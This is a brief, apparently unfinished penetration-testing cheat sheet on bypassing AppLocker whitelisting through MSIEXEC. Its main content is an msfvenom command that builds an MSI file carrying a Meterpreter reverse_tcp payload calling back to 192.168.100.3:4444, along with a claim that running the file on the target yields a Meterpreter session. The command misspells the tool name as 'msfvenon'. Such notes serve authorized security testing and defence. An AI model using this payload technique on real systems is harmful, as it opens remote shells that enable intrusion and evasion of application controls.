# Application Whitelisting Bypasses
TODO
## MSIEXEC
MSIEXEC is a Microsoft utility which can be used to install applications. If MSI files are not blocked by AppLocker then it can allow an attacker to bypass AppLocker executable rules. 

Metasploit MSFVenom can be used to generate MSI files that contain a Meterpreter payload:

`msfvenon -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.100.3 LPORT=4444 -f msi > pentestlab.msi`

![MSI - Meterpreter Payload](https://pentestlab.files.wordpress.com/2017/06/msi-meterpreter-payload.png)

Execution of the MSI file on the target system will return a Meterpreter session:

![MSIEXEC - Meterpreter](https://pentestlab.files.wordpress.com/2017/06/msiexec-meterpreter.png)
